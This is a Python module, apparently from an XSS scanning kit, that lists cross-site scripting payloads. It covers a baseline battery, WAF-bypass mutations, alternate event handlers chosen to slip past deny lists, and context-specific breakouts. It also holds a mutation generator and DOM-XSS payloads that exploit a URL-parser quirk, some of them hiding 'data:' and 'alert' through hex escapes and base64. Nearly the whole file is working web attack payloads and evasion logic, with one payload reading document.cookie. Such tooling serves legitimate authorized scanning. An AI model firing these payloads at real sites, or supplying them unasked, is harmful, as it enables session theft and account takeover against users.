"""Payload sets: baseline battery (from our xsslab study), WAF-bypass mutations,
alternate event handlers not covered by typical deny lists, and context-aware
payloads (attribute breakouts, JS string breaks, URL schemes, DOM fragments).
"""
from __future__ import annotations

import re
from typing import Iterable

# ---------------------------------------------------------------------------
# Baseline battery (our xsslab battery.py, 68 payloads) + kit extras
# ---------------------------------------------------------------------------
BASE_PAYLOADS: list[str] = [
    # baseline probes
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<svg onload=alert`1`>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<details open ontoggle=alert(1)>",
    "<body onload=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<select autofocus onfocus=alert(1)>",
    "<textarea autofocus onfocus=alert(1)>",
    "<keygen autofocus onfocus=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<a href=javascript:alert(1)>c</a>",
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    # case / spacing / encoding mutations
    "<ScRiPt>alert(1)</ScRiPt>",
    "<script >alert(1)</script>",
    "<script\t>alert(1)</script>",
    "<script\n>alert(1)</script>",
    "<script\x0C>alert(1)</script>",
    "<svg\x09onload=alert(1)>",
    "<svg\x0Aonload=alert(1)>",
    "<svg\x0Donload=alert(1)>",
    "<svg\x00onload=alert(1)>",
    "<svg/OnLoAd=alert(1)>",
    "<svg onload=alert&lpar;1&rpar;>",
    "<svg onload=alert(1) //",
    "<svg onload=/**/alert(1)>",
    "<svg onload=alert(1);>",
    "<svg onload=alert(1)?>",
    # JS context breaks
    '";alert(1)//',
    '";alert(1);"',
    '"-alert(1)-"',
    "</script><script>alert(1)</script>",
    "</script><svg onload=alert(1)>",
    "\\'-alert(1)-\\'",
    "\\';alert(1)//",
    "</textarea><svg onload=alert(1)>",
    "</title><svg onload=alert(1)>",
    # attribute context
    '" onfocus=alert(1) autofocus x="',
    "' onfocus=alert(1) autofocus x='",
    '" onmouseover=alert(1) x="',
    "javascript:alert(1)",
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    "&#106;avascript:alert(1)",
    "&#x6A;avascript:alert(1)",
    "jav&#x09;ascript:alert(1)",
    # encoding / split
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    '<img src="x" onerror="alert(1)"',
    "<svg><script>alert&#40;1&#41;</script>",
    "<svg><script>{alert(1)}</script>",
    "<math><mtext><table><mglyph><style><!--</style><img src=--><img src=x onerror=alert(1)>",
    '<xss id=x tabindex=1 onactivate=alert(1)></xss>',
    '<xss style="animation-name:x" onanimationstart=alert(1)>',
    '<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart=alert(1)>',
    # polyglot-ish
    "javascript:/*--></title></style></textarea></script></svg><svg onload=alert(1)>",
    "'\"><svg onload=alert(1)>",
    "<svg onload=alert(1)>\"'`>",
    # unicode / duplicate attribute quirks
    "<svg onload=alert(1) onload=alert(2)>",
    "<svg/onload=alert(1) onload=alert(1)>",
    "<%00svg onload=alert(1)>",
    "<svg onload=alert(1)%00>",
    "\\<svg onload=alert(1)>",
    # kit extras
    "<script>alert(document.domain)</script>",
    "<img src=x onerror=prompt(document.cookie)>",
    '<iframe src="javascript:alert(document.cookie)">',
    '<img src="a" onerror=\'eval(atob("cHJvbXB0KDEpOw=="))\'',
    "<x>%00%00%00%00%00%00%00<script>alert(1)</script>",
    "<svg><style><img title=\"</style><img src=x onerror=alert(1)>\">",
    "<button popovertarget=x>x</button><details open ontoggle=alert(1)>",
    "<%2Fstyle><%2Fscript><script>alert%28\"XSS\"%29<%2Fscript>",
]
BASE_PAYLOADS = list(dict.fromkeys(BASE_PAYLOADS))

# ---------------------------------------------------------------------------
# WAF-bypass battery (from our report.md + the reference scanner screenshots)
# ---------------------------------------------------------------------------
WAF_BYPASS_PAYLOADS: list[str] = [
    "<ScRiPt>alert(1)</ScRiPt>",
    "<svg/OnLoAd=alert(1)>",
    "<img src=x oNeRrOr=alert(1)>",
    "java\tscript:alert(1)",
    "jav&#x09;ascript:alert(1)",
    "&#106;avascript:alert(1)",
    "&#x6A;avascript:alert(1)",
    "<script >alert(1)</script>",
    "<script\t>alert(1)</script>",
    "<script\n>alert(1)</script>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<svg><script>alert&#40;1&#41;</script>",
    "<svg><script>{alert(1)}</script>",
    '<xss id=x tabindex=1 onactivate=alert(1)></xss>',
    '<xss style="animation-name:x" onanimationstart=alert(1)>',
    '<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart=alert(1)>',
    '" onfocus=alert(1) autofocus x="',
    "' onfocus=alert(1) autofocus x='",
    "</script><script>alert(1)</script>",
    "</textarea><svg onload=alert(1)>",
    "</title><svg onload=alert(1)>",
    "<zqx oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto><zqx>",
    "<svg><set attributeName=x dur=1s onbegin=\"self[''];x['alert'](1)\">",
    "<button popovertarget=x>x</button><details open ontoggle=alert(1)>",
    "<svg><style><img title=\"</style><img src=x onerror=confirm&#40;1&#41;\">",
    "<button oninterest=alert(1)>x</button>",
    "<body onpagereveal=alert(1)>",
    "<details open ontoggle=alert`1`>",
    "<svg onload=alert\u00601\u0060>",
    "<svg onload=window['al'+'ert'](1)>",
    "<img src=x onerror=window['al'+'ert'](1)>",
]
WAF_BYPASS_PAYLOADS = list(dict.fromkeys(WAF_BYPASS_PAYLOADS))

# Event handlers frequently missing from custom WAF deny lists
ALT_EVENTS = [
    "onbegin", "ontoggle", "onfocus", "onmouseover", "onanimationstart", "onactivate",
    "oncontentvisibilityautostatechange", "oninterest", "onpagereveal", "onpageshow",
    "onpointerover", "onbeforetoggle", "ontransitionend", "onformdata", "onauxclick",
    "onwheel", "onscroll", "onresize", "onfocusin", "onwebkitAnimationEnd",
]


def alt_event_payloads(alert: str = "alert(1)") -> list[str]:
    out: list[str] = []
    for ev in ALT_EVENTS:
        escaped = re.sub(r'[A-Z]', lambda m: m.group(0).lower(), ev)
        if escaped in ("ontoggle",):
            out.append(f"<details open {escaped}={alert}>")
        elif escaped in ("onbegin",):
            out.append(f"<svg><animate {escaped}={alert} attributeName=x dur=1s>")
        elif escaped in ("onanimationstart", "onwebkitanimationend"):
            out.append(f"<xss style=\"animation-name:x\" {escaped}={alert}>")
        elif escaped in ("onfocus", "onfocusin"):
            out.append(f"<input autofocus {escaped}={alert}>")
        elif escaped in ("onmouseover", "onpointerover"):
            out.append(f"<div {escaped}={alert}>x</div>")
        elif escaped in ("oncontentvisibilityautostatechange",):
            out.append(f"<zqx {escaped}={alert} style=display:block;content-visibility:auto><zqx>")
        else:
            out.append(f"<body {escaped}={alert}>")
    return list(dict.fromkeys(out))


ALT_EVENT_PAYLOADS = alt_event_payloads()

# ---------------------------------------------------------------------------
# Context-aware payloads
# ---------------------------------------------------------------------------
CONTEXT_PAYLOADS: dict[str, list[str]] = {
    "html": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
    ],
    "attr-dq": [
        '" onfocus=alert(1) autofocus x="',
        '" autofocus onfocus=alert(1) x="',
        '"><svg onload=alert(1)>',
        '" onmouseover=alert(1) x="',
    ],
    "attr-sq": [
        "' onfocus=alert(1) autofocus x='",
        "' autofocus onfocus=alert(1) x='",
        "'><svg onload=alert(1)>",
    ],
    "attr": [
        '" onfocus=alert(1) autofocus x="',
        "' onfocus=alert(1) autofocus x='",
    ],
    "script": [
        "';alert(1);//",
        '";alert(1)//',
        "</script><script>alert(1)</script>",
        "</script><svg onload=alert(1)>",
        '"-alert(1)-"',
        "\\';alert(1)//",
    ],
    "comment": [
        "--><svg onload=alert(1)>",
        "--><img src=x onerror=alert(1)>",
        "-->'><script>alert(1)</script>",
    ],
    "url": [
        "javascript:alert(1)",
        "java\tscript:alert(1)",
        "&#106;avascript:alert(1)",
    ],
    "dom": [
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<script>alert(1)</script>",
    ],
}

# ---------------------------------------------------------------------------
# Mutation helpers
# ---------------------------------------------------------------------------
_TAG_START = re.compile(r"<\s*(script|img|svg|details|body|input|textarea|select|iframe|video|audio|marquee|object|embed)", re.I)
_EVENT_ATTR = re.compile(r"\b(on[a-z]+)\s*=", re.I)
_SCHEME = re.compile(r"javascript:", re.I)
_ALERT_CALL = re.compile(r"(alert|prompt|confirm)\s*(?:\(\s*1\s*\)|`1`)")


def _alt_case(word: str) -> str:
    """Swap case letters after the first (e.g. script -> sCrIpT)."""
    if len(word) < 2:
        return word
    out = [word[0].lower()]
    for ch in word[1:]:
        out.append(ch.upper() if ch.islower() else ch.lower())
    return "".join(out)


def waf_variants(payload: str, limit: int = 6) -> list[str]:
    """Generate a bounded list of WAF-evasion mutations for *payload*."""
    variants: list[str] = []

    # 1) case mutation of tag name and event handlers / scheme
    case_mutated = _TAG_START.sub(lambda m: "<" + _alt_case(m.group(1)), payload)
    case_mutated = _EVENT_ATTR.sub(lambda m: _alt_case(m.group(1)) + "=", case_mutated)
    case_mutated = _SCHEME.sub("JaVaScRiPt:", case_mutated)
    if case_mutated != payload:
        variants.append(case_mutated)

    # 2) whitespace between tag name and next attribute
    ws = re.sub(r"^<\s*(script|img|svg|details|body|input|textarea|select|iframe|video|audio|marquee)", lambda m: "<" + m.group(1) + "\t", payload, flags=re.I)
    if ws != payload:
        variants.append(ws)

    # 3) alternate alert function / template literal
    if _ALERT_CALL.search(payload):
        variants.append(_ALERT_CALL.sub(lambda m: ("prompt" if m.group(1) != "prompt" else "confirm") + "(1)", payload))
        variants.append(_ALERT_CALL.sub(lambda m: m.group(1) + "`1`", payload))
        variants.append(_ALERT_CALL.sub(lambda m: "window['al' + 'ert'](1)", payload))

    # 4) alternate event handler name when an on* handler is present
    if _EVENT_ATTR.search(payload):
        variants.append(_EVENT_ATTR.sub("onbegin=", payload, count=1))
        variants.append(_EVENT_ATTR.sub("oncontentvisibilityautostatechange=", payload, count=1))

    # 5) comment injection before alert
    if "alert(1)" in payload:
        variants.append(payload.replace("alert(1)", "alert/**/(1)", 1))

    # de-duplicate, drop identical to payload, cap
    seen = {payload}
    out: list[str] = []
    for v in variants:
        if v not in seen:
            seen.add(v)
            out.append(v)
        if len(out) >= limit:
            break
    return out


def context_payloads(context: str) -> list[str]:
    """Payloads tuned to the reflection context detected by reflection.py."""
    if context in CONTEXT_PAYLOADS:
        return list(CONTEXT_PAYLOADS[context])
    if context == "attr":
        return list(CONTEXT_PAYLOADS["attr"])
    return list(CONTEXT_PAYLOADS["html"])


def personalize(payload: str, uid: int | str) -> str:
    """Replace alert(1)/prompt(1)/confirm(1) with alert(<uid>) so the headless
    browser dialog message correlates with this exact attempt."""
    return _ALERT_CALL.sub(lambda m: "alert(" + str(uid) + ")", payload)


def all_base_payloads() -> list[str]:
    """Baseline + WAF bypass + alternate event handlers (de-duplicated)."""
    return list(dict.fromkeys(BASE_PAYLOADS + WAF_BYPASS_PAYLOADS + ALT_EVENT_PAYLOADS))


def payload_counts() -> dict[str, int]:
    return {
        "base": len(BASE_PAYLOADS),
        "waf_bypass": len(WAF_BYPASS_PAYLOADS),
        "alt_events": len(ALT_EVENT_PAYLOADS),
        "all": len(all_base_payloads()),
    }


def resolve_payload_filter(spec, context: str = "html") -> list[str]:
    """Resolve a `-p/--payloads` filter into concrete payload strings.

    *spec* is a comma-separated string or a list of tokens. Each token may be:
      * a set name: `all`, `base`, `waf_bypass`/`waf`, `alt_events`/`alt`,
        `context`, or a context name (`html`, `script`, `attr-dq`, ...);
      * a 1-based payload id in `all_base_payloads()` (e.g. `1`);
      * any other non-empty token, treated as a literal payload.
    """
    if isinstance(spec, str):
        tokens = [t.strip() for t in spec.split(",") if t.strip()]
    else:
        tokens = [str(t).strip() for t in (spec or []) if str(t).strip()]
    universe = all_base_payloads()
    out: list[str] = []
    for tok in tokens:
        low = tok.lower()
        if low == "all":
            out += universe
        elif low == "base":
            out += BASE_PAYLOADS
        elif low in ("waf", "waf-bypass", "waf_bypass", "wafbypass"):
            out += WAF_BYPASS_PAYLOADS
        elif low in ("alt", "alt-events", "alt_events", "events"):
            out += ALT_EVENT_PAYLOADS
        elif low == "context":
            out += context_payloads(context)
        elif low in CONTEXT_PAYLOADS:
            out += CONTEXT_PAYLOADS[low]
        elif tok.isdigit():
            idx = int(tok)
            if 1 <= idx <= len(universe):
                out.append(universe[idx - 1])
        else:
            out.append(tok)
    return list(dict.fromkeys(out))


# ---------------------------------------------------------------------------
# Redirect sinks + URL-parser quirk DOM-XSS payloads
# (cf. "One Link to Account Takeover via a URL Parser Quirk", MushroomWasp)
#
# Sanitizer pattern that keeps only pathname+search of
#   new URL(value, origin)
# is bypassed with a NON-SPECIAL scheme:  `lol:javascript:alert(1)`
# -> url.pathname === "javascript:alert(1)" -> location.href = javascript:...
# ---------------------------------------------------------------------------
REDIRECT_PARAMS: list[str] = [
    "next_url", "next", "nexturl", "nextUrl", "next_page", "nextpage",
    "redirect", "redirect_uri", "redirect_url", "redirect_to", "redirectUrl", "redir",
    "return", "return_to", "returnTo", "return_url", "returnUrl", "returnurl",
    "url", "uri", "goto", "go", "dest", "destination", "target", "to",
    "link", "forward", "continue", "back", "callback", "callback_url",
    "r", "u", "out", "view", "ref", "referer", "path",
]


def redirect_payloads(uid: int | str) -> list[str]:
    """DOM-XSS values for a redirect sink that parses input with `new URL()`."""
    n = str(uid)
    alert = "alert(" + n + ")"
    return [
        "javascript:" + alert,            # direct (when no sanitizer / href sink)
        "lol:javascript:" + alert,        # non-special scheme -> pathname = javascript:...
        "x:javascript:" + alert,
        "a:javascript:" + alert,
        "javascript://%0a" + alert,
        "\tjavascript:" + alert,
    ]


def redirect_waf_bypass_payloads(uid: int | str) -> list[str]:
    """WAF-evasion shapes for the URL-parser quirk.

    When a rule blocks `alert`, parentheses, quotes, `<`, brackets, backticks
    and the literal `data:`, build the payload at runtime: a javascript: URL
    whose expression concatenates a <script src="data:text/javascript;base64,...">
    string using hex escapes (\\x3c / \\x3e) and split literals ('dat' + 'a:').
    Neither `data:` nor `alert` appears literally in the payload text.
    """
    import base64

    n = str(uid)
    b64 = base64.b64encode(("alert(" + n + ")").encode()).decode()
    # quoted attribute variant: <script src="data:text/javascript;base64,<b64>"></script>
    quoted = (
        "lol:javascript:a='\\x3c';b='dat';"
        "a+'script src=\"'+b+'a:text/javascript;base64," + b64 + "\"\\x3e'+a+'/script\\x3e'"
    )
    # unquoted (writeup shape)
    unquoted = (
        "lol:javascript:a='\\x3c';b='dat';"
        "a+'script src='+b+'a:text/javascript;base64," + b64 + "\\x3e'+a+'/script\\x3e'"
    )
    return [quoted, unquoted]

